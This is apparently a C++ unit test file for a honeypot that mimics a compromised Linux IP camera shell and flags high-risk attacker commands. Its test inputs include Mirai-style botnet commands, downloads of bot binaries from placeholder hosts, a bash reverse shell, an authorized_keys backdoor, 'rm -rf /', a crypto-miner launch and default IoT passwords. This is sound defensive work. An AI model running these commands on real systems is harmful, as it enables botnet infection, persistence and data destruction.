// Build: g++ -std=c++17 -Wall -Isarab tests/responder_test.cpp sarab/responder.cpp -o rt && ./rt
#include <cstdio>
#include <string>

#include "responder.h"

static int g_pass = 0, g_fail = 0;

#define CHECK(cond)                                                     \
    do {                                                                \
        if (cond) { ++g_pass; std::printf("PASS  %s\n", #cond); }       \
        else { ++g_fail; std::printf("FAIL  %s  (line %d)\n", #cond, __LINE__); } \
    } while (0)

#define CHECK_EQ(got, want)                                             \
    do {                                                                \
        std::string g_ = (got), w_ = (want);                            \
        if (g_ == w_) { ++g_pass; std::printf("PASS  %s\n", #got); }    \
        else { ++g_fail; std::printf("FAIL  %s  (line %d)\n  got:  [%s]\n  want: [%s]\n", \
                                     #got, __LINE__, g_.c_str(), w_.c_str()); } \
    } while (0)

static bool contains(const std::string& h, const std::string& n) {
    return h.find(n) != std::string::npos;
}

static bool hasBareLF(const std::string& s) {
    for (size_t i = 0; i < s.size(); ++i)
        if (s[i] == '\n' && (i == 0 || s[i - 1] != '\r')) return true;
    return false;
}

int main() {
    // --- Mirai-style sequence
    {
        FakeShell sh;
        CHECK_EQ(respondChain(sh, "enable"), "");
        CHECK_EQ(respondChain(sh, "system"), "");
        CHECK_EQ(respondChain(sh, "shell"), "");
        CHECK_EQ(respondChain(sh, "sh"), "");
        CHECK_EQ(respondChain(sh, "/bin/busybox ECCHI"), "ECCHI: applet not found");
        CHECK_EQ(respondChain(sh, "enable; system; shell; sh; /bin/busybox ECCHI"),
                 "ECCHI: applet not found");
        CHECK_EQ(respondChain(sh, "/bin/busybox whoami"), "root");
        CHECK_EQ(respondChain(sh, "./dvrHelper"), "");
    }

    // --- basic commands
    {
        FakeShell sh;
        CHECK_EQ(respondChain(sh, "whoami"), "root");
        CHECK_EQ(respondChain(sh, "id"), "uid=0(root) gid=0(root)");
        CHECK_EQ(respondChain(sh, "uname -a"),
                 "Linux ipcam 3.10.14 #1 PREEMPT Tue Mar 12 10:40:02 CST 2019 armv7l GNU/Linux");
        CHECK_EQ(respondChain(sh, "nproc"), "1");
        CHECK_EQ(respondChain(sh, "pwd"), "/");
        CHECK(contains(respondChain(sh, "ls"), "tmp"));
        CHECK(contains(respondChain(sh, "cat /etc/passwd"), "root:x:0:0"));
        CHECK(contains(respondChain(sh, "cat /proc/mounts"), "squashfs"));
        CHECK(contains(respondChain(sh, "free"), "Mem:"));
        CHECK(contains(respondChain(sh, "ps"), "PID"));
        CHECK(contains(respondChain(sh, "help"), "Built-in"));
        CHECK_EQ(respondChain(sh, "foobar -x"), "-sh: foobar: not found");
        CHECK_EQ(respondChain(sh, ""), "");
    }

    // --- chained commands and cd
    {
        FakeShell sh;
        CHECK_EQ(respondChain(sh, "whoami && id"), "root\r\nuid=0(root) gid=0(root)");
        CHECK_EQ(respondChain(sh, "cd /tmp; pwd"), "/tmp");
        CHECK_EQ(sh.cwd, "/tmp");
        CHECK_EQ(respondChain(sh, "cd ..; pwd || whoami"), "/\r\nroot");
        CHECK_EQ(respondChain(sh, "cd /nope"),
                 "-sh: cd: can't cd to /nope: No such file or directory");
        CHECK_EQ(respondChain(sh, "cat /proc/cpuinfo | grep proc"),
                 respondChain(sh, "cat /proc/cpuinfo"));
    }

    // --- downloads land in the fake filesystem
    {
        FakeShell sh;
        respondChain(sh, "cd /tmp");
        std::string w = respondChain(sh, "wget http://1.2.3.4/bins/bot.arm7");
        CHECK(contains(w, "Connecting to 1.2.3.4"));
        CHECK(contains(w, "100%"));
        CHECK(contains(respondChain(sh, "ls"), "bot.arm7"));
        CHECK_EQ(sh.files[0], "/tmp/bot.arm7");

        respondChain(sh, "wget http://1.2.3.4/x -O a.sh");
        respondChain(sh, "curl -o b.bin http://evil.example/payload");
        respondChain(sh, "tftp -g -r c.mips 1.2.3.4");
        std::string ls = respondChain(sh, "ls");
        CHECK(contains(ls, "a.sh"));
        CHECK(contains(ls, "b.bin"));
        CHECK(contains(ls, "c.mips"));

        respondChain(sh, "chmod 777 bot.arm7; rm -rf bot.arm7");
        CHECK(!contains(respondChain(sh, "ls"), "bot.arm7"));
        CHECK_EQ(respondChain(sh, "cat nothere"), "cat: nothere: No such file or directory");
    }

    // --- redirects
    {
        FakeShell sh;
        CHECK_EQ(respondChain(sh, "echo hi > /tmp/f"), "");
        CHECK(contains(respondChain(sh, "ls /tmp"), "f"));
        CHECK_EQ(respondChain(sh, "whoami >/dev/null"), "");
        CHECK_EQ(respondChain(sh, "whoami > /dev/null 2>&1; id"), "uid=0(root) gid=0(root)");
        CHECK_EQ(respondChain(sh, "echo -e 'hello world'"), "hello world");
    }

    // --- limits
    {
        FakeShell sh;
        for (int i = 0; i < 40; ++i) {
            char buf[64];
            std::snprintf(buf, sizeof buf, "wget http://1.2.3.4/f%d", i);
            respondChain(sh, buf);
        }
        CHECK(sh.files.size() <= 32);
        std::string big;
        for (int i = 0; i < 20; ++i) big += "cat /proc/cpuinfo;";
        CHECK(respondChain(sh, big).size() <= 2048);
    }

    // --- CRLF everywhere
    {
        FakeShell sh;
        const char* cmds[] = {"cat /proc/cpuinfo", "cat /etc/passwd", "cat /proc/mounts",
                              "free", "ps", "help", "wget http://h/x", "curl http://h/y",
                              "whoami; id; uname -a"};
        for (const char* c : cmds) {
            std::string out = respondChain(sh, c);
            if (hasBareLF(out)) { ++g_fail; std::printf("FAIL  bare LF in: %s\n", c); }
            else { ++g_pass; std::printf("PASS  no bare LF: %s\n", c); }
            CHECK(out.empty() || out.back() != '\n');
        }
    }

    // --- isHighRisk
    CHECK(isHighRisk("wget http://x/y"));
    CHECK(isHighRisk("CURL http://x"));
    CHECK(isHighRisk("chmod +x bot"));
    CHECK(isHighRisk("cd /tmp/; ls"));
    CHECK(isHighRisk("echo ssh-rsa AAA >> ~/.ssh/authorized_keys"));
    CHECK(isHighRisk("rm -rf /"));
    CHECK(isHighRisk("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"));
    CHECK(isHighRisk("./XMRig --donate-level 1"));
    CHECK(isHighRisk("sh x.sh"));
    CHECK(!isHighRisk("cat /etc/shadow"));  // no ".sh" substring; list is spec-only
    CHECK(!isHighRisk("whoami"));
    CHECK(!isHighRisk("uname -a"));
    CHECK(!isHighRisk("cat /proc/cpuinfo"));
    CHECK(!isHighRisk("ls -la /"));

    // --- isWeakPassword
    CHECK(isWeakPassword("admin"));
    CHECK(isWeakPassword("xc3511"));
    CHECK(isWeakPassword("1234"));
    CHECK(!isWeakPassword("Xk9#pq"));
    CHECK(!isWeakPassword("ADMIN"));
    CHECK(!isWeakPassword(""));

    std::printf("\n%d passed, %d failed\n", g_pass, g_fail);
    return g_fail ? 1 : 0;
}
